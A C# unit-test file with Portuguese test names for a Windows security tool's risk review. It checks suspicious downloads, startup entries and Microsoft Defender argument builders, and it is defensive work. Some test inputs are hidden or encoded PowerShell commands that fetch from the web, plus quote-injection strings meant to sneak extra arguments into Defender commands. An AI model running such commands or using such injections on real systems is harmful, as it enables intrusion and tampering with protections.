using Clarion.Core.Security;
using Clarion.Core.Startup;

namespace Clarion.Core.Tests.Security;

public sealed class RiskReviewTests
{
    private static readonly DateTimeOffset s_now = new(2026, 12, 26, 14, 20, 0, TimeSpan.FromHours(-3));

    private const string Downloads = @"C:\Users\ana\Downloads\";

    private static StartupEntry Startup(string path, string? command = null, bool enabled = true) =>
        new("App", command ?? $"\"{path}\"", path, StartupSource.UserRegistry, enabled);

    private static ReviewItem? Download(string name, SignatureState signature, double days = 2, bool internet = true) =>
        RiskReview.Evaluate(new FileFacts(Downloads + name, signature, internet, s_now.AddDays(-days)), s_now);

    private static ReviewItem? AtStartup(string path, SignatureState signature, string? command = null, bool enabled = true) =>
        RiskReview.Evaluate(new FileFacts(path, signature, Startup: Startup(path, command, enabled)), s_now);

    [Fact]
    public void Programa_assinado_passa_sem_perguntar()
    {
        Assert.Null(Download("instalador.exe", SignatureState.Trusted));
        Assert.Null(AtStartup(@"C:\Users\ana\AppData\Local\Discord\Update.exe", SignatureState.Trusted));
    }

    [Fact]
    public void Sem_conseguir_ler_a_assinatura_nao_acusa()
    {
        Assert.Null(Download("instalador.exe", SignatureState.Unknown));
        Assert.Null(AtStartup(@"C:\Users\ana\AppData\Roaming\x\x.exe", SignatureState.Unknown));
    }

    [Fact]
    public void Falta_de_assinatura_sozinha_nao_basta()
    {
        Assert.Null(Download("jogo.exe", SignatureState.None, internet: false));
        Assert.Null(Download("jogo.exe", SignatureState.None, days: 15));
        Assert.Null(AtStartup(@"C:\Program Files\App\app.exe", SignatureState.None));
    }

    [Fact]
    public void Download_novo_sem_assinatura_pede_uma_olhada()
    {
        var item = Download("jogo.exe", SignatureState.None);
        Assert.Equal(RiskLevel.Check, item!.Level);
        Assert.Contains("há 2 dias", Assert.Single(item.Reasons), StringComparison.Ordinal);
    }

    [Theory]
    [InlineData("fatura.pdf.exe", true)]
    [InlineData("foto.jpg      .scr", true)]
    [InlineData("app.v2.exe", false)]
    [InlineData("relatorio.exe.pdf", false)]
    public void Programa_que_finge_ser_documento_e_suspeito_mesmo_assinado(string name, bool suspicious) =>
        Assert.Equal(suspicious ? RiskLevel.Suspicious : null, Download(name, SignatureState.Trusted)?.Level);

    [Fact]
    public void Arquivo_alterado_depois_de_assinado_e_suspeito() =>
        Assert.Equal(RiskLevel.Suspicious, Download("app.exe", SignatureState.Broken, internet: false)!.Level);

    [Fact]
    public void Inicializacao_sem_assinatura_depende_da_pasta()
    {
        Assert.Equal(RiskLevel.Check, AtStartup(@"C:\Users\ana\AppData\Roaming\upx\updater.exe", SignatureState.None)!.Level);
        Assert.Equal(RiskLevel.Suspicious, AtStartup(@"C:\Users\ana\AppData\Local\Temp\updater.exe", SignatureState.None)!.Level);
        Assert.Null(AtStartup(@"C:\Users\ana\AppData\Roaming\upx\updater.exe", SignatureState.None, enabled: false));
    }

    [Theory]
    [InlineData("powershell.exe -File C:\\backup.ps1", RiskLevel.Check)]
    [InlineData("powershell.exe -w hidden -enc SQBFAFgA", RiskLevel.Suspicious)]
    [InlineData("powershell.exe iwr https://exemplo.com/a", RiskLevel.Suspicious)]
    public void Script_na_inicializacao(string command, RiskLevel expected) =>
        Assert.Equal(expected, AtStartup(@"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe", SignatureState.Trusted, command)!.Level);

    [Fact]
    public void Liberado_vale_so_para_o_mesmo_conteudo()
    {
        var item = Download("jogo.exe", SignatureState.None)!;
        var key = RiskReview.TrustKey(item, "AA");
        Assert.NotEqual(key, RiskReview.TrustKey(item, "BB"));
        Assert.Equal((Downloads + "jogo.exe").ToUpperInvariant(), RiskReview.TrustedPath(key));
    }

    [Theory]
    [InlineData(@"C:\Users\ana\Meus arquivos\a.exe", "-Scan -ScanType 3 -File \"C:\\Users\\ana\\Meus arquivos\\a.exe\"")]
    [InlineData(@"D:\", "-Scan -ScanType 3 -File \"D:\\\\\"")]
    [InlineData("a.exe", null)]
    [InlineData("C:\\a\" -Cancel \"", null)]
    [InlineData("C:\\a\nb", null)]
    public void Caminho_da_verificacao_e_conferido(string path, string? expected) => Assert.Equal(expected, DefenderCommand.ScanArguments(path));

    [Fact]
    public void Restaurar_usa_o_caminho_e_so_aceita_nome_limpo()
    {
        Assert.Equal("-Restore -FilePath \"C:\\a.exe\"", DefenderCommand.RestoreArguments(@"C:\a.exe", "Trojan:Win32/X"));
        Assert.Equal("-Restore -Name \"Trojan:Win32/Wacatac.B!ml\"", DefenderCommand.RestoreArguments(null, "Trojan:Win32/Wacatac.B!ml"));
        Assert.Null(DefenderCommand.RestoreArguments(null, "X\" -All"));
        Assert.Null(DefenderCommand.RestoreArguments("a\"b", "Trojan:Win32/X"));
    }

    [Theory]
    [InlineData(1, DetectionStatus.Pending)]
    [InlineData(3, DetectionStatus.Quarantined)]
    [InlineData(102, DetectionStatus.Pending)]
    [InlineData(99, DetectionStatus.Unknown)]
    public void Situacao_do_achado(int id, DetectionStatus expected) => Assert.Equal(expected, ThreatDetection.ParseStatus(id));

    [Theory]
    [InlineData("Trojan:Win32/Wacatac.B!ml", "Cavalo de Troia")]
    [InlineData("PUADlManager:Win32/InstallCore", "Programa indesejado")]
    [InlineData("Coisa", "Ameaça")]
    [InlineData(null, "Ameaça")]
    public void Tipo_da_ameaca_em_portugues(string? name, string expected) => Assert.Equal(expected, ThreatNames.Describe(name));

    [Fact]
    public void Historico_tem_limite()
    {
        IReadOnlyList<ProtectionEvent> log = [];
        for (var i = 0; i < ProtectionLog.Limit + 5; i++)
        {
            log = ProtectionLog.Add(log, new ProtectionEvent(s_now, $"{i}", string.Empty));
        }

        Assert.Equal(ProtectionLog.Limit, log.Count);
        Assert.Equal($"{ProtectionLog.Limit + 4}", log[0].Title);
    }
}
